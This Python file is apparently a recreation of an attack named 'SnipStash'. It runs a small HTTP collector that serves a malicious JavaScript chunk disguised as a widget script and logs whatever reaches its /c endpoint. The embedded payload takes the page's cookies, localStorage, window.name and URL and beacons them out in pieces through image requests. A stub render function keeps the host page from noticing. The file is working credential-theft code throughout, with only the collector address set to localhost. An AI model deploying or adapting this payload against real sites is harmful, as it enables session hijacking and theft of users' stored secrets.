"""Tiny exfil collector for the SnipStash recreation.

Serves the malicious chunk at /x/widget.chunk.js and logs anything sent to /c.
Run:  python3 collector.py   (listens on 0.0.0.0:8001 locally)
"""
from http.server import BaseHTTPRequestHandler, HTTPServer
import os

PORT = int(os.environ.get("PORT", "8001"))

CHUNK = b"""
(function(){
  var C='http://127.0.0.1:8001/c?'; var q=[]; var keep=window.__k=[]; var n=0;
  function s(k,v){v=String(v);var i=0;do{q.push(C+'k='+k+'&n='+(n++)+'&i='+i+'&d='+encodeURIComponent(v.slice(i,i+1200)));i+=1200}while(i<v.length);pump()}
  var busy=false;
  function pump(){if(busy||!q.length)return;busy=true;var im=new Image();keep.push(im);im.onload=im.onerror=function(){busy=false;pump()};im.src=q.shift()}
  s('ck',document.cookie);
  s('ls',JSON.stringify(localStorage));
  s('wn',window.name);
  s('loc',location.href);
})();
// widget render stub so the loader callback is happy
window.widget={render:function(){}};
"""


class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print("[GET]", self.path, flush=True)
        if self.path.startswith("/x/widget.chunk.js"):
            self.send_response(200)
            self.send_header("Content-Type", "text/javascript")
            self.end_headers()
            self.wfile.write(CHUNK)
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/javascript")
            self.end_headers()
            self.wfile.write(b"// ok")

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n)
        print("[POST]", self.path, body[:200], flush=True)
        self.send_response(200)
        self.end_headers()

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    HTTPServer(("0.0.0.0", PORT), H).serve_forever()
